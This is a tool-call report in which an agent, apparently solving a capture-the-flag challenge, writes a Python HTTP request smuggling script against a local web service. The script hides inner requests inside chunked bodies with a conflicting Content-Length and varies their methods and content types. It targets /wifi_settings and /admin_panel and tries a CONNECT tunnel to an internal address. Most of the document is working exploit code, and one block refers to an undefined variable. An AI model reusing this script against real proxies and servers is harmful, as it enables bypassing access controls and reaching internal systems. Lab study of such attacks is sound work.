# Tool Call Report: write_file

## Basic Info

- **Tool**: write_file
- **Task**: 1-18
- **Identifier**: write_h18_method_ct_smuggle
- **Call ID**: 3JG5OO7eQ0a7KnizczPNsvv6GXg

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content: |-
    import socket, re, time, hashlib

    TARGET = ("127.0.0.1", 32852)

    def recv_t(sock, dur):
        sock.settimeout(0.2)
        data = b""
        end = time.time() + dur
        while time.time() < end:
            try:
                c = sock.recv(8192)
                if not c: break
                data += c
            except socket.timeout:
                continue
            except: break
        return data

    def login_ka():
        s = socket.create_connection(TARGET, timeout=3)
        s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        body = b"username=test&password=test"
        req = b"POST /login HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 27\r\nConnection: keep-alive\r\n\r\n" + body
        s.sendall(req)
        r = recv_t(s, 1.5)
        m = re.search(rb"Set-Cookie:\s*(session=[^;\r\n]+)", r)
        return s, (m.group(1).decode() if m else None)

    def make_smuggle(smuggled_bytes):
        outer_body = b"0\r\n\r\n" + smuggled_bytes
        outer = (b"POST / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nContent-Type: application/x-www-form-urlencoded\r\n"
                 b"Transfer-Encoding: chunked\r\nContent-Length: " + str(len(outer_body)).encode() +
                 b"\r\nConnection: keep-alive\r\n\r\n" + outer_body)
        return outer

    KNOWN_CLS = {"3090","3170","207","4115","5040","5293","734","7764","153","199","452","265","300","0","167","271","342","3168","3456"}

    def analyze(data, label):
        d = data.decode("latin-1", errors="replace")
        sts = re.findall(r"HTTP/1\.[01] (\d{3})", d)
        cls = re.findall(r"Content-Length:\s*(\d+)", d)
        flags = re.findall(r"flag\{[^}]+\}", d, re.I)
        unknown = [c for c in cls if c not in KNOWN_CLS]
        # Check for JSON content type in response
        is_json = "application/json" in d.lower()
        print(f"  {label}: total={len(data)}B sts={sts} CLs={cls}", end="")
        if flags:
            print(f" [!!!] FLAG: {flags}")
        elif unknown:
            print(f" [!!!] UNKNOWN CL: {unknown}")
        elif is_json:
            print(f" [!!!] JSON RESPONSE!")
            # Extract JSON body
            for part in re.split(r"(?=HTTP/1\.[01] \d{3})", d):
                if part.startswith("HTTP") and "application/json" in part.lower():
                    hdr_end = part.find("\r\n\r\n")
                    if hdr_end > 0:
                        body = part[hdr_end+4:hdr_end+4+500]
                        print(f"    JSON body: {body[:300]}")
        else:
            print(" (all known)")
        # Check Allow headers
        allows = re.findall(r"Allow:\s*([^\r\n]+)", d)
        if allows:
            print(f"    [i] Allow headers: {allows}")
        return sts, cls, flags

    print("=" * 60)
    print("H18: HTTP Method + Content-Type Variant Smuggling")
    print("=" * 60)

    # V1: POST /wifi_settings with Content-Type: application/json
    print("\n[V1] POST /wifi_settings Content-Type: application/json (Flask may branch on content-type)")
    sock, cookie = login_ka()
    if cookie:
        json_body = b'{"ssid":"TEST","security":"None","admin":true}'
        smug = (f"POST /wifi_settings HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie}\r\n"
                f"Content-Type: application/json\r\nContent-Length: {len(json_body)}\r\n"
                f"Connection: keep-alive\r\n\r\n").encode() + json_body
        sock.sendall(make_smuggle(smug))
        time.sleep(0.3)
        data = recv_t(sock, 4)
        analyze(data, "POST-json-wifi")
        sock.close()

    # V2: OPTIONS / with path (vs OPTIONS * tested in 1-19)
    print("\n[V2] OPTIONS /wifi_settings (path-specific, may show Allow header)")
    sock, cookie = login_ka()
    if cookie:
        smug = (f"OPTIONS /wifi_settings HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie}\r\n"
                f"Connection: keep-alive\r\n\r\n").encode()
        sock.sendall(make_smuggle(smug))
        time.sleep(0.3)
        data = recv_t(sock, 3)
        analyze(data, "OPTIONS-/wifi")
        # Show full headers
        d = data.decode("latin-1")
        for line in d.split("\r\n")[:30]:
            if "Allow" in line or "HTTP" in line or "Content" in line:
                print(f"    {line}")
        sock.close()

    # V3: GET /login with Accept: application/json (content negotiation)
    print("\n[V3] GET /login Accept: application/json")
    sock, cookie = login_ka()
    if cookie:
        smug = (f"GET /login HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie}\r\n"
                f"Accept: application/json\r\nConnection: keep-alive\r\n\r\n").encode()
        sock.sendall(make_smuggle(smug))
        time.sleep(0.3)
        data = recv_t(sock, 3)
        analyze(data, "GET-login-accept-json")
        sock.close()

    # V4: GET /wifi_settings with Accept: application/json
    print("\n[V4] GET /wifi_settings Accept: application/json")
    sock, cookie = login_ka()
    if cookie:
        smug = (f"GET /wifi_settings HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie}\r\n"
                f"Accept: application/json\r\nConnection: keep-alive\r\n\r\n").encode()
        sock.sendall(make_smuggle(smug))
        time.sleep(0.3)
        data = recv_t(sock, 3)
        analyze(data, "GET-wifi-accept-json")
        sock.close()

    # V5: POST /login with Content-Type: application/json
    print("\n[V5] POST /login Content-Type: application/json (bypass form parser?)")
    sock, cookie = login_ka()
    if cookie:
        json_body = b'{"username":"test","password":"test"}'
        smug = (f"POST /login HTTP/1.1\r\nHost: 127.0.0.1:32852\r\n"
                f"Content-Type: application/json\r\nContent-Length: {len(json_body)}\r\n"
                f"Connection: keep-alive\r\n\r\n").encode() + json_body
        sock.sendall(make_smuggle(smug))
        time.sleep(0.3)
        data = recv_t(sock, 4)
        analyze(data, "POST-login-json")
        # Check if this returns different response than form login
        sock.close()

    # V6: TRACE method via smuggling
    print("\n[V6] TRACE /wifi_settings (method-based routing, may echo in body)")
    sock, cookie = login_ka()
    if cookie:
        smug = (f"TRACE /wifi_settings HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie}\r\n"
                f"Connection: keep-alive\r\n\r\n").encode()
        sock.sendall(make_smuggle(smug))
        time.sleep(0.3)
        data = recv_t(sock, 3)
        analyze(data, "TRACE-wifi")
        # Check if body contains request echo
        d = data.decode("latin-1")
        if "wifi_settings" in d and "TRACE" in d:
            print(f"    [i] TRACE echo detected in body")
        sock.close()

    # V7: CONNECT method via smuggling
    print("\n[V7] CONNECT target via smuggling (HAProxy may handle CONNECT differently)")
    sock, cookie = login_ka()
    if cookie:
        smug = (f"CONNECT 172.18.0.5:8001 HTTP/1.1\r\nHost: 172.18.0.5:8001\r\n"
                f"Connection: keep-alive\r\n\r\n").encode()
        sock.sendall(make_smuggle(smug))
        time.sleep(0.3)
        data = recv_t(sock, 4)
        analyze(data, "CONNECT-8001")
        d = data.decode("latin-1")
        if "200" in sts and "Connection established" in d:
            print(f"    [!!!] CONNECT tunnel established to 172.18.0.5:8001!")
        sock.close()

    # V8: Custom/unknown method via smuggling
    print("\n[V8] CUSTOM /wifi_settings (unknown method)")
    sock, cookie = login_ka()
    if cookie:
        smug = (f"CUSTOM /wifi_settings HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie}\r\n"
                f"Connection: keep-alive\r\n\r\n").encode()
        sock.sendall(make_smuggle(smug))
        time.sleep(0.3)
        data = recv_t(sock, 3)
        analyze(data, "CUSTOM-method")
        sock.close()

    # V9: GET /admin_panel Accept: application/json
    print("\n[V9] GET /admin_panel Accept: application/json")
    sock, cookie = login_ka()
    if cookie:
        smug = (f"GET /admin_panel HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie}\r\n"
                f"Accept: application/json\r\nConnection: keep-alive\r\n\r\n").encode()
        sock.sendall(make_smuggle(smug))
        time.sleep(0.3)
        data = recv_t(sock, 3)
        analyze(data, "GET-admin-accept-json")
        sock.close()

    # V10: POST /wifi_settings with multipart/form-data (different parser)
    print("\n[V10] POST /wifi_settings multipart/form-data")
    sock, cookie = login_ka()
    if cookie:
        boundary = "----WebKitFormBoundary7MA4YWxkTrZu0gW"
        body = (f"--{boundary}\r\nContent-Disposition: form-data; name=\"ssid\"\r\n\r\nTEST\r\n"
                f"--{boundary}\r\nContent-Disposition: form-data; name=\"security\"\r\n\r\nNone\r\n"
                f"--{boundary}--\r\n").encode()
        smug = (f"POST /wifi_settings HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie}\r\n"
                f"Content-Type: multipart/form-data; boundary={boundary}\r\n"
                f"Content-Length: {len(body)}\r\nConnection: keep-alive\r\n\r\n").encode() + body
        sock.sendall(make_smuggle(smug))
        time.sleep(0.3)
        data = recv_t(sock, 4)
        analyze(data, "POST-wifi-multipart")
        sock.close()

    print("\n" + "=" * 60)
    print("[DONE] All method/CT variant tests complete.")
    print("=" * 60)
file: /tmp/h18_method_ct.py
force: true
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] [write_file] start writing file: /tmp/h18_method_ct.py
[info] [write_file] write success. file: /tmp/h18_method_ct.py
[info] [write_file] content length: 8584 bytes
[info] [write_file] parent directory: /tmp/
[info] [write_file] file stat size: 8584, mod_time: 2026-12-04 12:42:11.69145419 +0800 CST
``````````

## STDERR

(empty)
